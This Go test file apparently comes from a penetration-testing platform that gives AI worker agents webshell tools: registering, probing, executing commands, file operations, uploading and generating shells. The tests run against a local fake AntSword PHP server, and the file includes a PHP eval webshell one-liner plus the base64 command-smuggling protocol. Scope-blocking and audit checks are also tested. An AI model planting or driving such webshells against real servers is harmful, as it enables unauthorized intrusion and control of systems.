package server

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/chu0119/pojun/agent"
	"github.com/chu0119/pojun/db"
	"github.com/chu0119/pojun/vault"
	"github.com/chu0119/pojun/webshell"
)

func wsB64Between(s, prefix, suffix string) (string, bool) {
	i := strings.Index(s, prefix)
	if i < 0 {
		return "", false
	}
	rest := s[i+len(prefix):]
	j := strings.Index(rest, suffix)
	if j < 0 {
		return "", false
	}
	return rest[:j], true
}

type fakePHPRecorder struct {
	mu    sync.Mutex
	cmds  []string
	files map[string][]byte
}

func (fr *fakePHPRecorder) recordCmd(cmd string) {
	if fr == nil {
		return
	}
	fr.mu.Lock()
	fr.cmds = append(fr.cmds, cmd)
	fr.mu.Unlock()
}

func (fr *fakePHPRecorder) recordFile(path string, data []byte) {
	if fr == nil {
		return
	}
	fr.mu.Lock()
	if fr.files == nil {
		fr.files = map[string][]byte{}
	}
	fr.files[path] = append([]byte(nil), data...)
	fr.mu.Unlock()
}

func (fr *fakePHPRecorder) appendFile(path string, data []byte) {
	if fr == nil {
		return
	}
	fr.mu.Lock()
	if fr.files == nil {
		fr.files = map[string][]byte{}
	}
	fr.files[path] = append(fr.files[path], data...)
	fr.mu.Unlock()
}

// fakeAntSwordPHP emulates the AntSword raw PHP eval shell protocol enough for
// probe/exec/read/list/write tests.
func fakeAntSwordPHP(t *testing.T) *httptest.Server {
	t.Helper()
	return fakeAntSwordPHPRec(t, nil)
}

func fakeAntSwordPHPRec(t *testing.T, rec *fakePHPRecorder) *httptest.Server {
	t.Helper()
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_ = r.ParseForm()
		code := r.FormValue("pass")
		switch {
		case strings.HasPrefix(code, "echo base64_decode('"):
			if b64, ok := wsB64Between(code, "echo base64_decode('", "')"); ok {
				if b, err := base64.StdEncoding.DecodeString(b64); err == nil {
					_, _ = w.Write(b)
					return
				}
			}
			_, _ = w.Write([]byte("bad probe"))
		case strings.Contains(code, "ini_get('disable_functions')"):
			_, _ = w.Write([]byte(`CTFP_JSON:{"functions":["shell_exec","file_get_contents","file_put_contents","scandir"],"disable_functions":"","ld_preload":"","platform":"linux"}`))
		case strings.Contains(code, "SUO5PATH:"):
			_, _ = w.Write([]byte("SUO5PATH:/var/www/html"))
		case strings.Contains(code, "$c=base64_decode('"):
			if b64, ok := wsB64Between(code, "$c=base64_decode('", "')"); ok {
				if b, err := base64.StdEncoding.DecodeString(b64); err == nil {
					rec.recordCmd(string(b))
					if resp, handled := fakePHPCmdResponse(string(b)); handled {
						_, _ = w.Write([]byte(resp))
						return
					}
					_, _ = w.Write([]byte("mock-output:" + string(b)))
					return
				}
			}
			_, _ = w.Write([]byte("bad exec"))
		case strings.Contains(code, "fread"):
			_, _ = w.Write([]byte(`CTFP_JSON:{"data":"aGVsbG8=","truncated":false}`))
		case strings.Contains(code, "scandir"):
			_, _ = w.Write([]byte(`CTFP_JSON:[{"name":"a.txt","size":5,"is_dir":false,"mod_time":""},{"name":"sub","size":0,"is_dir":true}]`))
		case strings.Contains(code, "file_put_contents"):
			n := 0
			if pb64, ok := wsB64Between(code, "$p=base64_decode('", "')"); ok {
				if pathBytes, err := base64.StdEncoding.DecodeString(pb64); err == nil {
					if b64, ok := wsB64Between(code, "$data=base64_decode('", "')"); ok {
						if b, err := base64.StdEncoding.DecodeString(b64); err == nil {
							n = len(b)
							if strings.Contains(code, "FILE_APPEND") {
								rec.appendFile(string(pathBytes), b)
							} else {
								rec.recordFile(string(pathBytes), b)
							}
						}
					}
				}
			}
			_, _ = w.Write([]byte(fmt.Sprintf("CTFP_INT:%d", n)))
		default:
			_, _ = w.Write([]byte("ok"))
		}
	}))
}

func wsSessionTestEnv(t *testing.T) (*Server, *Manager, int64) {
	t.Helper()
	m, err := NewManager(t.TempDir(), "")
	if err != nil {
		t.Skipf("postgres unavailable (%v)", err)
	}
	t.Cleanup(func() { _ = m.Close() })
	dir := t.TempDir()
	vs, err := vault.Open(dir, dir, m.pg)
	if err != nil {
		t.Fatal(err)
	}
	task, err := m.CreateTaskWithOptions(fmt.Sprintf("ws session %d", time.Now().UnixNano()), "goal", db.TaskCreateOptions{})
	if err != nil {
		t.Fatal(err)
	}
	taskID := mustTaskID(t, task.ID)
	t.Cleanup(func() {
		_, _ = m.pg.Exec(`DELETE FROM tunnels WHERE task_id=$1`, taskID)
		_, _ = m.pg.Exec(`DELETE FROM webshell_audit WHERE task_id=$1`, taskID)
		_, _ = m.pg.Exec(`DELETE FROM webshells WHERE task_id=$1`, taskID)
		_, _ = m.pg.Exec(`DELETE FROM credentials WHERE task_id=$1`, taskID)
		_, _ = m.DeleteTask(task.ID, DeleteTaskOptions{})
	})
	return &Server{m: m, vault: vs}, m, taskID
}

func wsPostJSON(t *testing.T, handler http.HandlerFunc, pathID, method, body string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(method, "/x", strings.NewReader(body))
	if pathID != "" {
		req.SetPathValue("id", pathID)
	}
	rec := httptest.NewRecorder()
	handler(rec, req)
	return rec
}

func TestWebshellSessionProbeExecFileopAndScope(t *testing.T) {
	s, m, taskID := wsSessionTestEnv(t)
	target := fakeAntSwordPHP(t)
	defer target.Close()

	// 1) Create session-mode php shell (auto probe via AntSword raw eval).
	rec := wsPostJSON(t, s.createWebshell, "", "POST", fmt.Sprintf(
		`{"task_id":%d,"name":"php-eval","url":"%s","shell_type":"php","secret":"pass","authorized":true}`, taskID, target.URL))
	if rec.Code != 200 {
		t.Fatalf("create session status=%d body=%s", rec.Code, rec.Body.String())
	}
	var created struct {
		ID       int64                `json:"id"`
		Webshell *webshellRow         `json:"webshell"`
		Probe    webshell.ProbeResult `json:"probe"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &created); err != nil || created.ID == 0 {
		t.Fatalf("decode create: %v body=%s", err, rec.Body.String())
	}
	if created.Webshell == nil || created.Webshell.ShellType != webshell.KindPHP || created.Webshell.Status != "alive" {
		t.Fatalf("created row=%+v", created.Webshell)
	}
	if !created.Webshell.SecretSet || created.Webshell.AuthJSON == "" {
		t.Fatalf("secret not vaulted: %+v", created.Webshell)
	}
	if strings.Contains(created.Webshell.AuthJSON, "pass") {
		t.Fatalf("auth_json must not contain secret: %s", created.Webshell.AuthJSON)
	}
	var bodyTemplate, dbSecret string
	var credID int64
	if err := m.pg.QueryRow(`SELECT credential_id, body_template, auth_json FROM webshells WHERE id=$1`, created.ID).Scan(&credID, &bodyTemplate, &dbSecret); err != nil {
		t.Fatal(err)
	}
	if credID == 0 || bodyTemplate != "" {
		t.Fatalf("expected vault credential, got cred=%d body_template=%q", credID, bodyTemplate)
	}
	it, err := s.vault.Get(context.Background(), credID, -1)
	if err != nil || it == nil || it.Secret != "pass" {
		t.Fatalf("vault secret mismatch: %+v err=%v", it, err)
	}

	// 2) Exec via REST (session mode).
	rec = wsPostJSON(t, s.execWebshell, taskStr(created.ID), "POST", `{"command":"id"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "mock-output:id") {
		t.Fatalf("exec status=%d body=%s", rec.Code, rec.Body.String())
	}
	var auditCount int
	if err := m.pg.QueryRow(`SELECT count(*) FROM webshell_audit WHERE webshell_id=$1 AND command='id' AND ok=true AND output LIKE '%mock-output:id%'`, created.ID).Scan(&auditCount); err != nil || auditCount == 0 {
		t.Fatalf("audit missing output: err=%v n=%d", err, auditCount)
	}

	// 3) Probe via REST records alive + probe snapshot.
	rec = wsPostJSON(t, s.probeWebshell, taskStr(created.ID), "POST", `{}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"alive":true`) {
		t.Fatalf("probe status=%d body=%s", rec.Code, rec.Body.String())
	}

	// 4) Fileop list/read/write.
	rec = wsPostJSON(t, s.webshellFileop, taskStr(created.ID), "POST", `{"op":"list","path":"/tmp"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "a.txt") {
		t.Fatalf("fileop list status=%d body=%s", rec.Code, rec.Body.String())
	}
	rec = wsPostJSON(t, s.webshellFileop, taskStr(created.ID), "POST", `{"op":"read","path":"/tmp/a.txt"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), "hello") {
		t.Fatalf("fileop read status=%d body=%s", rec.Code, rec.Body.String())
	}
	rec = wsPostJSON(t, s.webshellFileop, taskStr(created.ID), "POST", `{"op":"write","path":"/tmp/b.txt","content":"abcde"}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"written":5`) {
		t.Fatalf("fileop write status=%d body=%s", rec.Code, rec.Body.String())
	}

	// 5) Scope enforcement: once the task has an explicit approved scope that does
	// not include 127.0.0.1, exec/probe/fileop/create are all blocked fail-closed
	// and recorded in scope_violations.
	as := m.Assets()
	if _, err := as.RegisterTaskAssetScopes(taskID, []db.ScopeInput{{Kind: "domain", Value: "in-scope.example"}}); err != nil {
		t.Fatalf("register scope: %v", err)
	}
	rec = wsPostJSON(t, s.execWebshell, taskStr(created.ID), "POST", `{"command":"whoami"}`)
	if rec.Code != 400 || !strings.Contains(rec.Body.String(), "scope_blocked") {
		t.Fatalf("scope-blocked exec status=%d body=%s", rec.Code, rec.Body.String())
	}
	rec = wsPostJSON(t, s.probeWebshell, taskStr(created.ID), "POST", `{}`)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"alive":false`) || !strings.Contains(rec.Body.String(), "scope_blocked") {
		t.Fatalf("scope-blocked probe status=%d body=%s", rec.Code, rec.Body.String())
	}
	rec = wsPostJSON(t, s.webshellFileop, taskStr(created.ID), "POST", `{"op":"list","path":"/tmp"}`)
	if rec.Code != 400 || !strings.Contains(rec.Body.String(), "scope_blocked") {
		t.Fatalf("scope-blocked fileop status=%d body=%s", rec.Code, rec.Body.String())
	}
	rec = wsPostJSON(t, s.createWebshell, "", "POST", fmt.Sprintf(
		`{"task_id":%d,"url":"%s","shell_type":"php","secret":"pass","authorized":true,"skip_probe":true}`, taskID, target.URL))
	if rec.Code != 400 || !strings.Contains(rec.Body.String(), "scope_blocked") {
		t.Fatalf("scope-blocked create status=%d body=%s", rec.Code, rec.Body.String())
	}
	violations, err := as.ListScopeViolations(taskID, 20)
	if err != nil {
		t.Fatal(err)
	}
	hits := 0
	for _, v := range violations {
		if v.Kind == db.ScopeViolationHTTP && v.Target == "127.0.0.1" {
			hits++
		}
	}
	if hits < 3 {
		t.Fatalf("expected scope violations recorded, got %d: %+v", hits, violations)
	}
}

func taskStr(id int64) string { return fmt.Sprintf("%d", id) }

func TestWebshellToolsScopeAndFlow(t *testing.T) {
	s, _, taskID := wsSessionTestEnv(t)
	target := fakeAntSwordPHP(t)
	defer target.Close()

	// All host tool names are present.
	names := map[string]bool{}
	for _, tl := range s.footholdHostTools() {
		names[tl.Name()] = true
	}
	for _, want := range footholdToolNames() {
		if !names[want] {
			t.Errorf("footholdHostTools missing %q", want)
		}
	}

	ctx := agent.WithRunInfo(context.Background(), agent.RunInfo{TaskID: taskID, Kind: agent.KindWorker})

	// register_session
	regTool := s.toolRegisterSession()
	raw, _ := json.Marshal(map[string]any{"url": target.URL, "shell_type": "php", "secret": "pass", "name": "agent-shell"})
	res, err := regTool.Call(ctx, raw, nil)
	if err != nil {
		t.Fatal(err)
	}
	text := res.Flatten()
	if !strings.Contains(text, `"shell_type":"php"`) || !strings.Contains(text, `"status":"alive"`) {
		t.Fatalf("register_session result: %s", text)
	}
	var regOut struct {
		Data webshellRow `json:"data"`
	}
	if err := json.Unmarshal([]byte(text), &regOut); err != nil || regOut.Data.ID == 0 {
		t.Fatalf("parse register result: %v %s", err, text)
	}
	sessID := regOut.Data.ID

	// session_exec
	execTool := s.toolSessionExec()
	raw, _ = json.Marshal(map[string]any{"session_id": sessID, "command": "whoami"})
	res, err = execTool.Call(ctx, raw, nil)
	if err != nil {
		t.Fatal(err)
	}
	if got := res.Flatten(); !strings.Contains(got, "mock-output:whoami") {
		t.Fatalf("session_exec result: %s", got)
	}

	// list_sessions includes the new session.
	listTool := s.toolListSessions()
	res, err = listTool.Call(ctx, json.RawMessage(`{}`), nil)
	if err != nil || !strings.Contains(res.Flatten(), "agent-shell") {
		t.Fatalf("list_sessions: err=%v text=%s", err, res.Flatten())
	}

	// generate_webshell returns encrypted php shell + key.
	genTool := s.toolGenerateWebshell()
	res, err = genTool.Call(ctx, json.RawMessage(`{"lang":"php"}`), nil)
	if err != nil {
		t.Fatal(err)
	}
	if got := res.Flatten(); !strings.Contains(got, "key_b64") || !strings.Contains(got, `"kind":"phpenc"`) {
		t.Fatalf("generate_webshell: %s", got)
	}

	// Scope block: add explicit scope that excludes 127.0.0.1 → session_exec refused.
	if _, err := s.m.Assets().RegisterTaskAssetScopes(taskID, []db.ScopeInput{{Kind: "domain", Value: "in-scope.example"}}); err != nil {
		t.Fatal(err)
	}
	raw, _ = json.Marshal(map[string]any{"session_id": sessID, "command": "id"})
	res, err = execTool.Call(ctx, raw, nil)
	if err != nil {
		t.Fatal(err)
	}
	if got := res.Flatten(); !strings.Contains(got, "scope_blocked") {
		t.Fatalf("session_exec scope not blocked: %s", got)
	}
	// Re-admit the loopback target so the session-* cleanup path is allowed again.
	if _, err := s.m.Assets().RegisterTaskAssetScopes(taskID, []db.ScopeInput{{Kind: "ip", Value: "127.0.0.1"}}); err != nil {
		t.Fatal(err)
	}

	// delete_session removes the row.
	delTool := s.toolDeleteSession()
	raw, _ = json.Marshal(map[string]any{"session_id": sessID})
	res, err = delTool.Call(ctx, raw, nil)
	if err != nil {
		t.Fatal(err)
	}
	if got := res.Flatten(); !strings.Contains(got, `"ok":true`) {
		t.Fatalf("delete_session: %s", got)
	}
	if x, _, gerr := s.webshellByID(sessID); gerr == nil && x != nil {
		t.Fatalf("session row not deleted: %+v", x)
	}
}

func TestWebshellFileopLimitsAndLegacyUnsupported(t *testing.T) {
	s, m, taskID := wsSessionTestEnv(t)
	target := fakeAntSwordPHP(t)
	defer target.Close()

	// Legacy template shell: fileop is rejected with a clear unsupported message.
	rec := wsPostJSON(t, s.createWebshell, "", "POST", fmt.Sprintf(
		`{"task_id":%d,"name":"legacy","url":"%s","method":"POST","body_template":"cmd={cmd}","encoding":"raw","authorized":true}`, taskID, target.URL))
	if rec.Code != 200 {
		t.Fatalf("create legacy: %d %s", rec.Code, rec.Body.String())
	}
	var legacy struct {
		ID int64 `json:"id"`
	}
	_ = json.Unmarshal(rec.Body.Bytes(), &legacy)
	rec = wsPostJSON(t, s.webshellFileop, taskStr(legacy.ID), "POST", `{"op":"list","path":"/"}`)
	if rec.Code != 400 || !strings.Contains(rec.Body.String(), "不支持") {
		t.Fatalf("legacy fileop status=%d body=%s", rec.Code, rec.Body.String())
	}

	// Single write decode cap: 8MB decoded → 413.
	big := make([]byte, webshellFileopMaxBytes+1)
	reqBody, _ := json.Marshal(map[string]any{"op": "write", "path": "/tmp/x", "encoding": "base64", "content": base64.StdEncoding.EncodeToString(big)})
	rec = wsPostJSON(t, s.webshellFileop, taskStr(legacy.ID), "POST", string(reqBody))
	if rec.Code != http.StatusRequestEntityTooLarge && rec.Code != http.StatusBadRequest {
		t.Fatalf("oversize write status=%d body=%s", rec.Code, rec.Body.String())
	}
	// decodeWebshellBody rejects bodies > 16MB with 413.
	huge := strings.Repeat("a", webshellFileopMaxBody+1)
	rr := httptest.NewRecorder()
	hreq := httptest.NewRequest("POST", "/x", strings.NewReader(huge))
	if decodeWebshellBody(rr, hreq, &map[string]any{}, webshellFileopMaxBody) {
		t.Fatal("expected body limit rejection")
	}
	if rr.Code != http.StatusRequestEntityTooLarge {
		t.Fatalf("body limit status=%d", rr.Code)
	}
	_ = m
}

func TestWebshellUploadToolAutoRegisters(t *testing.T) {
	s, m, taskID := wsSessionEnv2(t)
	shellSrv := fakeAntSwordPHP(t)
	defer shellSrv.Close()
	uploadSrv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if err := r.ParseMultipartForm(1 << 20); err != nil {
			http.Error(w, "bad form", http.StatusBadRequest)
			return
		}
		if _, _, err := r.FormFile("file"); err != nil {
			http.Error(w, "missing file", http.StatusBadRequest)
			return
		}
		_, _ = w.Write([]byte("upload-ok"))
	}))
	defer uploadSrv.Close()

	ctx := agent.WithRunInfo(context.Background(), agent.RunInfo{TaskID: taskID, Kind: agent.KindWorker})
	up := s.toolUploadWebshell()
	raw, _ := json.Marshal(map[string]any{
		"upload_url": uploadSrv.URL + "/upload", "shell_url": shellSrv.URL, "filename": "x.php",
		"content": "<?php @eval($_POST['pass']); ?>", "shell_type": "php", "secret": "pass",
	})
	res, err := up.Call(ctx, raw, nil)
	if err != nil {
		t.Fatal(err)
	}
	text := res.Flatten()
	if !strings.Contains(text, `"auto_registered":true`) || !strings.Contains(text, `"probe_ok":true`) {
		t.Fatalf("upload_webshell result: %s", text)
	}
	var found int
	if err := m.pg.QueryRow(`SELECT count(*) FROM webshells WHERE task_id=$1 AND url=$2 AND shell_type='php'`, taskID, shellSrv.URL).Scan(&found); err != nil || found != 1 {
		t.Fatalf("uploaded session not registered: err=%v n=%d", err, found)
	}
	// Retry upload with same URL updates the existing row instead of duplicating.
	res, err = up.Call(ctx, raw, nil)
	if err != nil {
		t.Fatal(err)
	}
	if err := m.pg.QueryRow(`SELECT count(*) FROM webshells WHERE task_id=$1 AND url=$2`, taskID, shellSrv.URL).Scan(&found); err != nil || found != 1 {
		t.Fatalf("upload dedupe failed: err=%v n=%d", err, found)
	}
}

func wsSessionEnv2(t *testing.T) (*Server, *Manager, int64) {
	t.Helper()
	return wsSessionTestEnv(t)
}

func TestSeedWebshellToolsBindsAgents(t *testing.T) {
	s, m, _ := wsSessionTestEnv(t)
	s.seedWebshellTools()
	rows, err := m.pg.ListTools()
	if err != nil {
		t.Fatal(err)
	}
	byKey := map[string][]string{}
	for _, r := range rows {
		byKey[r.Key] = r.Agents
	}
	for _, name := range footholdToolNames() {
		agents, ok := byKey[name]
		if !ok {
			t.Errorf("seedWebshellTools did not seed %q", name)
			continue
		}
		hasWorker := false
		for _, a := range agents {
			if a == "worker" {
				hasWorker = true
			}
		}
		if !hasWorker {
			t.Errorf("tool %q not bound to worker: %v", name, agents)
		}
	}
}
